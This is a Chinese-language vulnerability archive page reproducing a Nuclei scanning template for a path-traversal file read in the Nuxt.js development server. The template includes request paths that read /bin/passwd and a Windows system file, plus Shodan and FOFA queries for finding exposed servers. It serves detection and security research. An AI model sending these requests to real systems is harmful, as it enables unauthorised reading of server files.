---
title: 'nuxt-js-semi-lfi: Semi Arbitrary File Read in Dev Mode - Nuxt.js'
cve: ''
severity: 中危
type: ''
vendor: nuxt
product: nuxt js
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nuxt/nuxt-js-semi-lfi.yaml
biupoc_url: https://poc.biu.life/ti/P5ipZBV9zDK_R033c2AIm3L-ES3aW9KwXrZW8NBPnwcYUGn9-rj55aCYKRMwFZjhl6lCVW2Pl3yyAB9NqMwgEily62rNVWgLHSoqKW9wvXTJtyPoEQ
references:
- https://www.invicti.com/web-application-vulnerabilities/arbitrary-file-read-on-nuxt-js-development-server
- https://s4e.io/tools/nuxt-js-arbitrary-file-read-detection-scanner
- https://x.com/DhiyaneshDK/status/1669960013752811522
- https://github.com/projectdiscovery/nuclei-templates
- https://www.acunetix.com/vulnerabilities/web/arbitrary-file-read-on-nuxt-js-development-server/
- https://github.com/SirBugs/Priv8-Nuclei-Templates/blob/main/LFI/nuxt-path-traversal.yaml
---

# nuxt-js-semi-lfi: Semi Arbitrary File Read in Dev Mode - Nuxt.js

> 数据来源：[BiuPoC](https://poc.biu.life/ti/P5ipZBV9zDK_R033c2AIm3L-ES3aW9KwXrZW8NBPnwcYUGn9-rj55aCYKRMwFZjhl6lCVW2Pl3yyAB9NqMwgEily62rNVWgLHSoqKW9wvXTJtyPoEQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：nuxt js
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Arbitrary File Read in Dev Mode in Nuxt.js

## PoC

```yaml
id: nuxt-js-semi-lfi

info:
  name: Semi Arbitrary File Read in Dev Mode - Nuxt.js
  author: DhiyaneshDK
  severity: medium
  description: Arbitrary File Read in Dev Mode in Nuxt.js
  reference:
    - https://huntr.dev/bounties/7840cd32-af15-40cb-a148-7ef3dff4a0c2/
    - https://bryces.io/blog/nuxt3
    - https://twitter.com/fofabot/status/1669339995780558849
  classification:
    cpe: cpe:2.3:a:nuxt:framework:*:*:*:*:*:*:*:*
    cwe-id: CWE-22,CWE-73
  metadata:
    verified: "true"
    max-request: 2
    vendor: nuxt
    product: framework
    shodan-query: html:"buildAssetsDir" "nuxt"
    fofa-query: body="buildAssetsDir" && body="__nuxt"
  tags: huntr,lfi,nuxtjs,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/__nuxt_vite_node__/module//bin/passwd"
      - "{{BaseURL}}/__nuxt_vite_node__/module/C:/Windows/System32/calc.exe"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"plugin":'
          - '"pluginCode":'
          - '"id":'
        condition: and

      - type: word
        part: header
        words:
          - "application/json"
# digest: 4a0a00473045022001c24d03a8b00f855eb84f36cc00b4302817e186f10f49a1b31665302c60e856022100ea4ba8cc579f09b5099093179044b185436312417a85304474e08815b1762474:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nuxt-js-semi-lfi-semi-arbitrary-file-read-in-dev-mode-nuxt-js.yaml`](../../pocs/2025/2025_nuxt-js-semi-lfi-semi-arbitrary-file-read-in-dev-mode-nuxt-js.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nuxt/nuxt-js-semi-lfi.yaml
- https://www.invicti.com/web-application-vulnerabilities/arbitrary-file-read-on-nuxt-js-development-server
- https://s4e.io/tools/nuxt-js-arbitrary-file-read-detection-scanner
- https://x.com/DhiyaneshDK/status/1669960013752811522
- https://github.com/projectdiscovery/nuclei-templates
- https://www.acunetix.com/vulnerabilities/web/arbitrary-file-read-on-nuxt-js-development-server/
- https://github.com/SirBugs/Priv8-Nuclei-Templates/blob/main/LFI/nuxt-path-traversal.yaml
